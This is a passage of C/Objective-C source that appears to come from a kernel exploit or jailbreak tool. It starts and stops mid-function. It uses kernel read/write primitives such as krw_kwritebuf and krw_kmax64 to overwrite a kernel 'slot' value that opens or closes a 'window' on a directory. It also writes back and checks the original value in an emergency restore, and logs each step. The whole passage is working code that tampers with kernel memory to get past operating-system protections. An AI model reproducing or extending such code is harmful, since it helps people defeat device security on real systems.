                int restoreStatus = KRWStatusInvalidArgument;
                if (gPWOriginal > current) {
                    restoreStatus = krw_kmax64(gPWSlot, gPWOriginal);
                }
                if (restoreStatus != KRWStatusOK) {
                    restoreStatus = krw_kwritebuf(gPWSlot, &gPWOriginal,
                                                  sizeof gPWOriginal);
                }
                uint64_t back = 0;
                BOOL backOK = restoreStatus == KRWStatusOK &&
                    Read(walk, gPWSlot, &back, sizeof back,
                         "name slot restored") && back == gPWOriginal;
                Log(walk, @"window: emergency restore status=%d ok=%d",
                    restoreStatus, backOK);
            }
            Fail(walk, @"window: %s failed at slot %#llx",
                 open_ ? "open" : "close", gPWSlot);
            break;
        }
        Log(walk, @"window: %s %@ (slot %#llx value %#llx)",
            open_ ? "open" : "closed", directory, gPWSlot, value);
        result = 1;
    } while (0);
    if (openedSession) krw_kread_bulk_session_end();
    if (failure) *failure = walk->failure;
    return result;
}
